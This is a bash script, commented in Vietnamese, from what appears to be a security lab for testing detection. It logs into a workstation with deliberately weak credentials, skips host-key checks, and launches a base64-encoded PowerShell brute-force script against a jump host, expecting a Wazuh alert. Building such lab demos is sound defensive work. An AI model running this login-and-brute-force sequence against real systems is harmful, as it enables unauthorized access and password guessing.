#!/usr/bin/env bash
# Bản bash của demo_attack_ws01.ps1 (dự phòng: chạy từ một máy Linux, vd auditor-01). Cần OpenSSH >= 8.4 (SSH_ASKPASS_REQUIRE).
#   bash lab/scripts/demo_attack_ws01.sh
# Bước 1: SSH vào ws-01 bằng helpdesk/123456 (lỗi gài WIN-005). Bước 2: trên ws-01 chạy ws01_bruteforce.ps1 (dò mật khẩu
# olddev trên jump-01 qua luồng F7). Chỉ dùng trong lab.
set -euo pipefail
WS=${WS:-10.10.10.51}; USER_WS=${USER_WS:-helpdesk}; PASS_WS=${PASS_WS:-123456}
here=$(cd "$(dirname "$0")" && pwd)
enc=$(iconv -f utf-8 -t utf-16le "$here/ws01_bruteforce.ps1" | base64 -w0)
ask=$(mktemp); printf '#!/bin/sh\necho %s\n' "$PASS_WS" > "$ask"; chmod 700 "$ask"
trap 'rm -f "$ask"' EXIT
echo "[Internet -> ws-01] Đăng nhập $USER_WS@$WS bằng mật khẩu yếu ..."
# -n: không chuyển stdin sang ws-01 (powershell.exe ở đầu kia sẽ chờ stdin nếu nó còn mở)
SSH_ASKPASS="$ask" SSH_ASKPASS_REQUIRE=force DISPLAY=:0 timeout -k 5 150 ssh -n -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR -o PubkeyAuthentication=no \
  -o PreferredAuthentications=password,keyboard-interactive -o NumberOfPasswordPrompts=1 -o ConnectTimeout=8 \
  "$USER_WS@$WS" "powershell -NoProfile -NonInteractive -EncodedCommand $enc"
echo "Xong. Chờ ~30 giây: Telegram báo 'Wazuh cảnh báo' trên jump-01 (từ 10.10.10.51)."
